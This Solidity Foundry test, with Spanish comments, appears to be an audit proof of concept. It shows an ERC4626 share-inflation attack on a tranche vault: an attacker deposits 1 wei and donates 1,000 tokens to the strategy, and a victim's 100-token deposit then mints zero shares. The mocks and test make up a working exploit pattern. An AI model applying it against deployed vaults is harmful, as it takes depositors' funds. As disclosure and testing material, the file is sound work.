// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Test.sol";
import { ERC20 } from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import { ERC4626 } from "@openzeppelin/contracts/token/ERC20/extensions/ERC4626.sol";
import { Math } from "@openzeppelin/contracts/utils/math/Math.sol";
import { IStrategy } from "contracts/tranches/interfaces/IStrategy.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

// Asset 18 decimales, como USDe / sUSDe
contract MockUSDe is ERC20 {
    constructor() ERC20("USDe", "USDe") {}
    function decimals() public pure override returns (uint8) { return 18; }
    function mint(address to, uint256 amt) external { _mint(to, amt); }
}

// Strategy que replica el comportamiento real:
// totalAssets() = balance real, o sea, DONABLE
contract MockStrategy is IStrategy {
    IERC20 public asset;
    constructor(IERC20 _asset) { asset = _asset; }
    function deposit(address, address, uint256 tokenAmount, uint256, address) external returns (uint256) { return tokenAmount; }
    function withdraw(address, address, uint256 tokenAmount, uint256, address, address) external returns (uint256) { return tokenAmount; }
    function withdraw(address, address, uint256 tokenAmount, uint256, address, address, bool) external returns (uint256) { return tokenAmount; }
    function totalAssets() external view returns (uint256) { return asset.balanceOf(address(this)); }
    function totalAssets(uint256, uint256) external view returns (uint256) { return asset.balanceOf(address(this)); }
    function reduceReserve(address, uint256, address) external {}
    function convertToAssets(address, uint256 tokenAmount, Math.Rounding) external view returns (uint256) { return tokenAmount; }
    function convertToTokens(address, uint256 baseAssets, Math.Rounding) external view returns (uint256) { return baseAssets; }
    function getSupportedTokens() external view returns (IERC20[] memory) {
        IERC20[] memory t = new IERC20[](1); t[0] = asset; return t;
    }
    function ensureRedeemable(address, address, uint256) external view {}
    function depositFeeBps(address) external view returns (uint256) { return 0; }
    function getCDOAddress() external view returns (address) { return address(0); }

}

// Tranche simplificado con LA MISMA lógica que verificamos en Tranche.sol:
// _decimalsOffset = 18 - underlyingDecimals
// totalAssets() = strategy.totalAssets()
contract MockTranche is ERC4626 {
    IStrategy public strategy;
    uint8 public immutable underlyingDecimals;
    constructor(IERC20 _asset, IStrategy _strat) ERC4626(_asset) ERC20("JRT", "JRT") {
        strategy = _strat;
        underlyingDecimals = 18;
    }
    function _decimalsOffset() internal view override returns (uint8) {
        return 18 - underlyingDecimals; // = 0 si asset es 18 decimales, como en Tranche.sol:452
    }
    function totalAssets() public view override returns (uint256) {
        return strategy.totalAssets(); // = cdo.totalAssets() -> Accounting -> strategy.totalAssets()
    }
    function _deposit(address caller, address receiver, uint256 assets, uint256 shares) internal override {
        super._deposit(caller, receiver, assets, shares);
        // CDO deposita al strategy, igual que en Tranche.sol _deposit()
        IERC20(asset()).transfer(address(strategy), assets);
    }
}

contract PoC24 is Test {
    MockUSDe asset;
    MockStrategy strat;
    MockTranche jrt;
    address attacker = address(0xA);
    address victim = address(0xB);

    function setUp() public {
        asset = new MockUSDe();
        strat = new MockStrategy(asset);
        jrt = new MockTranche(asset, strat);
        asset.mint(attacker, 10_000 ether);
        asset.mint(victim, 1_000 ether);
        vm.prank(attacker); asset.approve(address(jrt), type(uint256).max);
        vm.prank(victim); asset.approve(address(jrt), type(uint256).max);
    }

    function testInflationViaStrategyDonation() public {
        // 1. Atacante primer depositante: 1 wei
        vm.prank(attacker); jrt.deposit(1, attacker);
        assertEq(jrt.balanceOf(attacker), 1);
        assertEq(jrt.totalAssets(), 1);

        // 2. Atacante DONA al Strategy, NO al Tranche
        // En producción: dona USDe a sUSDe / al vault del Strategy
        vm.prank(attacker); asset.transfer(address(strat), 1_000 ether);
        assertEq(jrt.totalAssets(), 1 + 1_000 ether);

        // 3. Víctima deposita 100 ether, espera ~100 shares
        // Con offset=0: shares = 100 ether * 1 / (1 + 1000 ether) = 0 por redondeo
        vm.prank(victim); uint256 victimShares = jrt.deposit(100 ether, victim);

        emit log_named_uint("Victim shares (deberia ser ~100 ether)", victimShares);
        emit log_named_uint("Attacker shares", jrt.balanceOf(attacker));
        emit log_named_uint("TotalAssets", jrt.totalAssets());

        // VULNERABLE si esto pasa:
        assertEq(victimShares, 0, "INFLATION: victim gets 0 shares");
        // La victima perdio 100 ether, el atacante ahora posee el 100% del vault
    }
}
